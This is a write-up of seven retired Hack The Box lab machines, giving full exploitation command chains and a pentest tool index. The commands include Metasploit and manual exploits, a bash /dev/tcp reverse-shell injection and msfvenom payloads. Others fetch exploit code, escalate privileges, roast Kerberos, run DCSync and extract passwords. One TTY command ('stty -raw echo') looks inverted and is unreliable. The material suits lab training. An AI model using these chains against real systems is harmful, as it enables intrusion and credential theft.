# 05. Retired Hack The Box Machines — Attack Chain Breakdowns

> **HTB Terms of Service Compliance:** All machines documented below are **Retired** on Hack The Box and have official public walkthroughs enabled. No active machine solutions or proprietary exam content are included.

## Full Command Chains & Exploitation Logic (7 Retired Boxes)

Detailed technical breakdowns of 7 retired Hack The Box machines covering Windows, Linux, Web, and Active Directory attack chains—documenting every command, trigger condition, and exploitation step.

---

### 1. Blue — EternalBlue (`MS17-010`) — Windows · Easy

**Kill Chain Summary:** Exposed SMB (`445`) on unpatched Windows 7 / Server 2008 R2 -> `MS17-010` kernel RCE -> immediate `NT AUTHORITY\SYSTEM` shell (no privilege escalation required).

```bash
nmap -sC -sV <IP>                        # Port 445 open on legacy Windows build
msfconsole
use auxiliary/scanner/smb/smb_version    # Confirm exact Windows OS build before exploitation
set RHOSTS <IP> ; run                    # Confirms Windows 7 SP1

use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <IP> ; run                    # Exploits MS17-010 -> spawns SYSTEM shell
```

**Manual Exploitation (Without Metasploit):** Using `worawit/MS17-010` (`zzz_exploit.py`) with an accessible named pipe (e.g., `ntsvcs`) and a `msfvenom` reverse shell executable:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<YOU> LPORT=<PORT> -f exe > shell.exe
# Configure smb_pwn() inside zzz_exploit.py to upload and execute shell.exe via service_exec()
python2 zzz_exploit.py <IP> ntsvcs
```

---

### 2. Jerry — Apache Tomcat Manager WAR Upload — Windows · Easy

**Kill Chain Summary:** Apache Tomcat exposed on port `8080` -> default credentials (`tomcat:s3cret`) on `/manager/html` -> malicious `.war` deployment -> immediate `SYSTEM` shell.

```bash
nmap -p 8080 -sV <IP>                    # 8080/tcp Apache Tomcat/7.0.88
msfconsole
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS <IP> ; run                    # Discovers tomcat:s3cret

use exploit/multi/http/tomcat_mgr_upload
set HttpUsername tomcat ; set HttpPassword s3cret
set RHOSTS <IP> ; set RPORT 8080
set LHOST <YOU> ; set LPORT 4444 ; run
# meterpreter > shell -> whoami = nt authority\system
```

---

### 3. Shocker — Shellshock (`CVE-2014-6271`) — Linux · Easy

**Kill Chain Summary:** Legacy Apache server hosting CGI scripts inside `/cgi-bin/` -> Bash environment variable command injection (`Shellshock`) -> passwordless `sudo /usr/bin/perl` -> `root`.

```bash
nmap -p- --min-rate 5000 <IP>            # Full port scan reveals non-standard SSH port 2222

# Fuzz /cgi-bin/ specifically with script extensions (.cgi, .sh, .pl, .py)
gobuster dir -u http://<IP>/cgi-bin/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x cgi,sh,pl,py
# Discovers /cgi-bin/user.sh

use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS <IP> ; set TARGETURI /cgi-bin/user.sh ; run    # Foothold as shelly

# Manual exploitation (EDB-34900):
./shellshock.py payload=reverse rhost=<IP> lhost=<YOU> lport=<PORT> pages=/cgi-bin/user.sh

# Privilege Escalation via sudo + GTFOBins:
sudo -l                                  # (root) NOPASSWD: /usr/bin/perl
sudo /usr/bin/perl -e 'exec "/bin/sh"'   # Escalates directly to root
```

---

### 4. Sau — SSRF -> Maltrail RCE -> `sudo` Pager Escape — Linux · Easy

**Kill Chain Summary:** `request-baskets v1.2.1` vulnerable to SSRF (`CVE-2023-27163`) -> exposes internal `Maltrail v0.53` service bound to filtered port `80` -> unauthenticated OS command injection -> `sudo systemctl status` pager escape (`!/bin/bash`) -> `root`.

```bash
# Nmap reveals: 22/tcp open (SSH), 80/tcp filtered, 55555/tcp open (request-baskets v1.2.1)

# 1) Confirm SSRF out-of-band callback
nc -lnvp 80
# Create a basket -> configure Forward URL = http://<YOUR-IP> -> Apply
curl http://<IP>:55555/<basket-id>       # Incoming HTTP hit confirms SSRF

# 2) Pivot SSRF to internal filtered service:
#    Set Forward URL = http://127.0.0.1:80, enable "Proxy Response" and "Expand Forward Path"
#    Request http://<IP>:55555/<basket-id> -> reveals internal Maltrail v0.53 instance

# 3) Exploit Maltrail v0.53 unauthenticated OS command injection (EDB-51676)
curl -s https://www.exploit-db.com/download/51676 > exploit.py
nc -lnvp 4444
python3 exploit.py <YOUR-IP> 4444 http://<IP>:55555/<basket-id>    # Foothold as puma

# Stabilize interactive TTY shell:
script /dev/null -c bash ; Ctrl+Z ; stty -raw echo ; fg

# Privilege Escalation via systemd pager escape (CVE-2023-26604):
sudo -l                                  # (root) NOPASSWD: /usr/bin/systemctl status trail.service
systemctl --version                      # systemd < 247 does not enforce LESSSECURE=1
sudo /usr/bin/systemctl status trail.service
# Inside the less pager prompt, execute:
!/bin/bash                               # Spawns root shell
```

---

### 5. Sea — WonderCMS XSS-to-RCE -> bcrypt -> Command Injection — Linux · Easy

**Kill Chain Summary:** Iterative directory fuzzing reveals WonderCMS `3.2.0` -> Stored/Reflected XSS (`CVE-2023-41425`) steals admin CSRF token and installs malicious theme/module -> `www-data` shell -> crack `bcrypt` hash in `database.js` -> `su amay` -> SSH local port forward internal monitoring app (`127.0.0.1:8080`) -> OS command injection -> `root`.

```bash
echo "<IP> sea.htb" | sudo tee -a /etc/hosts

# Multi-stage fuzzing with -fc 403 to uncover files behind restricted paths
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -u "http://sea.htb/FUZZ" -c -v
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -u "http://sea.htb/themes/FUZZ" -c -v
ffuf -c -w /usr/share/seclists/Discovery/Web-Content/quickhits.txt -u "http://sea.htb/themes/bike/FUZZ" -t 200 -fc 403

curl http://sea.htb/themes/bike/README.md    # Confirms WonderCMS
curl http://sea.htb/themes/bike/version      # Confirms v3.2.0 (CVE-2023-41425)

# Stage malicious module archive & send XSS link to admin via contact form
wget https://github.com/prodigiousMind/revshell/archive/refs/heads/main.zip
nc -lvvp 4444
python3 exploit.py http://sea.htb/index.php?page=LoginURL <YOU> 4444   # Shell as www-data

# Lateral movement www-data -> amay via flat-file database hash
cat /var/www/sea/data/database.js        # Strip escaped backslashes (\/) from bcrypt hash
echo '$2y$10$...' > hash.txt
hashcat -m 3200 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
cat /etc/passwd | grep /bin/bash         # Identifies local user: amay
su amay

# Privilege escalation amay -> root via internal service & command injection
netstat -ntlp                            # Discovers internal listener on 127.0.0.1:8080
ssh amay@sea.htb -L 8080:127.0.0.1:8080  # Forward internal port to local browser

# Inject command separator into log_file parameter (URL-encode in Burp via Ctrl+U):
log_file=/var/log/apache2/;bash -c 'bash -i >& /dev/tcp/<YOU>/4444 0>&1'
nc -lvvp 4444                            # Spawns root shell
```

---

### 6. Forest — Anonymous LDAP -> AS-REP -> `WriteDACL` -> DCSync — Windows DC · Easy

**Kill Chain Summary:** Domain Controller permits anonymous LDAP bind -> enumerate domain users -> `svc-alfresco` lacks Kerberos pre-authentication -> AS-REP Roasting -> WinRM access -> BloodHound shows `Account Operators` + `Exchange Windows Permissions` (`WriteDACL` on domain) -> create user, grant `DCSync`, dump `NTDS.dit` -> Pass-the-Hash as `Administrator`.

```bash
# 0. Nmap confirms Domain Controller (53, 88, 135, 139, 389, 445, 464, 636, 3268, 5985)
echo "<IP> htb.local FOREST.htb.local" | sudo tee -a /etc/hosts

# 1. Unauthenticated LDAP enumeration
ldapsearch -x -H ldap://<IP>:389 -b "dc=htb,dc=local"
./windapsearch.py -d htb.local --dc-ip <IP> -U

# 2. AS-REP Roast svc-alfresco
impacket-GetNPUsers htb.local/svc-alfresco -dc-ip <IP> -no-pass
john hash --fork=4 -w=/usr/share/wordlists/rockyou.txt    # Recovers s3rvice

# 3. Initial WinRM foothold
evil-winrm -i <IP> -u svc-alfresco -p s3rvice

# 4. BloodHound collection & analysis
upload SharpHound.exe
.\SharpHound.exe -c All
download 2025*_BloodHound.zip
# Path: svc-alfresco -> Account Operators -> Exchange Windows Permissions -> WriteDACL on Domain

# 5. Create new domain user & add to privileged groups (via Account Operators)
net user john abc123! /add /domain
net group "Exchange Windows Permissions" john /add
net localgroup "Remote Management Users" john /add

# 6. Abuse WriteDACL via PowerView to grant DCSync rights
upload PowerView.ps1
. .\PowerView.ps1
$pass = convertto-securestring 'abc123!' -asplain -force
$cred = new-object system.management.automation.pscredential('htb\john', $pass)
Add-ObjectACL -PrincipalIdentity john -Credential $cred -Rights DCSync

# 7. Execute DCSync remotely from Kali
impacket-secretsdump htb/john@<IP>

# 8. Pass-the-Hash as Domain Administrator
impacket-psexec administrator@<IP> -hashes aad3b435b51404eeaad3b435b51404ee:<NTLM>
```

---

### 7. Monteverde — Password Spray -> `azure.xml` -> AD Connect Dump — Windows DC · Medium

**Kill Chain Summary:** Anonymous LDAP enumeration -> build `users.txt` -> verify zero lockout policy -> horizontal password spray (`SABatchJobs:SABatchJobs`) -> spider SMB shares with `smbmap` -> discover `azure.xml` containing Azure AD credentials -> password reuse on `mhope` via WinRM -> extract plaintext Domain Admin credentials from Microsoft Azure AD Connect SQL database.

```bash
# 1. Anonymous LDAP bind & user extraction
python windapsearch.py -u "" --dc-ip <IP> -U --admin-objects    # Identifies AAD_* sync account
python windapsearch.py -u "" --dc-ip <IP> -U | grep '@' | cut -d ' ' -f 2 | cut -d '@' -f 1 | uniq > users.txt

# 2. Verify Account Lockout Threshold before spraying
enum4linux -a <IP>                            # Confirms Account Lockout Threshold: None

# 3. Horizontal password spray (including username == password candidates)
cat users.txt >> english-basic.txt
netexec smb <IP> -d megabank -u users.txt -p english-basic.txt
# Recovers SABatchJobs:SABatchJobs

# 4. Automated SMB share hunting for sensitive XML/config files
smbmap -u SABatchJobs -p SABatchJobs -d megabank -H <IP> -R
smbmap -u SABatchJobs -p SABatchJobs -d megabank -H <IP> -A '(xlsx|docx|txt|xml)' -R
cat 10.10.10.172-users_mhope_azure.xml          # Reveals Azure AD password: 4n0therD4y@n0th3r$

# 5. Cross-environment credential reuse via WinRM
evil-winrm -i <IP> -u mhope -p '4n0therD4y@n0th3r$'

# 6. Azure AD Connect credential extraction (from Windows ADSync service)
Get-Item -Path HKLM:\SYSTEM\CurrentControlSet\Services\ADSync
sqlcmd -S MONTEVERDE -Q "use ADsync; select instance_id,keyset_id,entropy from mms_server_configuration"

# Load adconnect.ps1 in memory via evil-winrm -s flag to decrypt AD sync account password
evil-winrm -i <IP> -u mhope -p '4n0therD4y@n0th3r$' -s .
adconnect.ps1
Get-ADConnectPassword                   # Decrypts Domain Administrator password
evil-winrm -i <IP> -u administrator -p 'd0m@in4dminyeah!'
```

---

### Master Tool Index Across Case Studies

| Tool | Primary Function | When to Deploy | Case Studies |
| :--- | :--- | :--- | :--- |
| `nmap` | Port & service discovery | Always first (`-sC -sV` + full `-p-` scan) | All |
| `ffuf` / `gobuster` | Directory, file, & vHost fuzzing | Every HTTP/HTTPS port (include script extensions & `-fc 403`) | Sea · Shocker |
| `curl` | Banner/version inspection & exploit download | Reading `README.md`/`version` files or fetching EDB PoCs | Sea · Sau |
| `ldapsearch` / `windapsearch` | Unauthenticated AD enumeration | Any DC with port `389` open (test anonymous bind first) | Forest · Monteverde |
| `enum4linux(-ng)` | Comprehensive SMB/AD & lockout policy enum | **Mandatory before any password spray** | Monteverde |
| `kerbrute` | Lockout-safe Kerberos user enum & spraying | When LDAP null bind is disabled | AD Workflow |
| `impacket-GetNPUsers` | AS-REP Roasting | Users with `DONT_REQ_PREAUTH` enabled | Forest |
| `john` / `hashcat` | Offline password hash cracking | Modes: `18200` AS-REP · `13100` TGS · `1000` NTLM · `3200` bcrypt | Forest · Sea |
| `evil-winrm` | Interactive Windows WinRM shell | Valid credentials + port `5985` open (`-s .` loads PS in memory) | Forest · Monteverde |
| `netexec` | SMB/WinRM/LDAP enumeration & spraying | Verifying credentials & spraying across domain users | Monteverde |
| `smbmap` / `smbclient` | SMB share listing & automated file download | Hunting for `.xml`, `.xlsx`, `.docx`, or config files on shares | Monteverde |
| `SharpHound` + `BloodHound` | Active Directory privilege graph mapping | After obtaining any valid domain user credential | Forest |
| `PowerView` (`Add-ObjectACL`) | Active Directory ACL modification | Abusing `WriteDACL` to grant `DCSync` privileges | Forest |
| `impacket-secretsdump` | Remote `NTDS.dit` / SAM dumping (`DCSync`) | Accounts holding `Replicating Directory Changes` rights | Forest |
| `impacket-psexec` / `wmiexec` | Remote Windows command execution / PtH | Lateral movement or `SYSTEM` shell via NTLM hash | Forest |
| `Metasploit` | Exploitation framework | Validated modules: `ms17_010`, `tomcat_mgr_upload`, `apache_mod_cgi` | Blue · Jerry · Shocker |
| `msfvenom` | Custom payload generation | Generating `.exe`, `.dll`, `.war`, or `.php` reverse shells | Blue |
| `searchsploit` | Local Exploit-DB lookup | Matching exact software versions to public CVEs | Sau · Shocker |
| `sqlcmd` | Native Windows SQL Server CLI | Querying local MSSQL / ADSync databases without uploads | Monteverde |
| `nc -lnvp` | Network listener | Catching reverse shells and out-of-band SSRF/XSS callbacks | Sau · Sea |
| `script /dev/null -c bash` | TTY shell stabilization | Upgrading basic reverse shells to full interactive terminals | Sau · Sea |
| `ssh -L` | Local SSH port forwarding | Exposing internal `127.0.0.1` web services to local browser | Sea |
| `LinEnum` / `linpeas` | Linux privilege escalation auditing | Immediately after establishing any Linux foothold | Shocker |
| `xfreerdp` | Linux RDP client | Interactive GUI access when valid creds + port `3389` are open | Windows Targets |

---
*Compiled by Mostafa Essam Mostafa (eCPPT) — Authorized Educational & Lab Reference Only.*
